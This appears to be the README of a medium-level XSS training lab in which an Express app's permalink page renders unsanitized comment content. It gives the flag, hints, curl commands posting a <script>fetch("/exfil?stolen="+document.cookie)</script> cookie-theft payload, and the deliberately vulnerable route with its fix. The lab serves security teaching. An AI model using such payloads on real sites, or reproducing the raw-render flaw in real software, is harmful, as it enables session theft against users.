# Sanitizer Bypass — Medium

**Category:** 03-xss
**Stack:** Node.js / Express / jsdom (admin bot)
**Difficulty:** Medium — the sanitizer is solid; a second rendering path skips it entirely

## Real-World Context

A classic real bug: sanitization applied correctly at one display
surface gets assumed to "already be handled" everywhere else the same
data appears. A permalink, an export/print view, an API response, an
RSS feed, an email digest — any additional way the same underlying
content gets rendered is a separate opportunity to forget the
sanitizer call entirely.

## Objective

The inline comment view strips every `on*` attribute now — the easy
tier's payload is dead there. Post a comment, then use its permalink
page instead.

Flag: `FLAG{sanitizer_bypass_permalink_medium_ok}`

## How to Run

```bash
chmod +x run.sh
./run.sh   # port 11302
```

Visit: `http://localhost:11302`

## Tools to Use

- **Burp Suite** (Repeater) — post a comment, then fetch its permalink
  page directly and compare the two renderings
- **curl** — post the payload and trigger/poll the review

## Hints

1. Confirm `<svg onload=...>` is genuinely dead in the inline comment
   view now.
2. Each comment has a `[permalink]` link. Check its raw HTML source —
   is it the same sanitized content, or something else?
3. The permalink is a full page load, not an `innerHTML` insertion —
   which means the `<script>`-via-innerHTML restriction from the DOM
   XSS labs doesn't apply here. A plain `<script>` tag works again.

## Curl Hints

```bash
curl -s -X POST http://localhost:11302/comments \
  --data-urlencode 'content=<script>fetch("/exfil?stolen="+document.cookie)</script>'

curl -s http://localhost:11302/flag-for-review
sleep 2
curl -s http://localhost:11302/check-solve
```

## What's Actually Happening (read after solving)

```js
app.get('/comments/:id/permalink', (req, res) => {
  res.send(`<!DOCTYPE html><html><body>${c.raw}</body></html>`);  // 🚨 c.raw, not c.content
});
```

The sanitized value (`content`) and the original value (`raw`) are both
stored, and the permalink route reaches for the wrong one — an easy
mistake when a feature is added later by someone who didn't write (or
reread) the sanitization code. The fix is structural, not just "add
another sanitize() call here too": store only the sanitized version at
all, so there's no raw copy left anywhere for a future feature to
accidentally reach for.
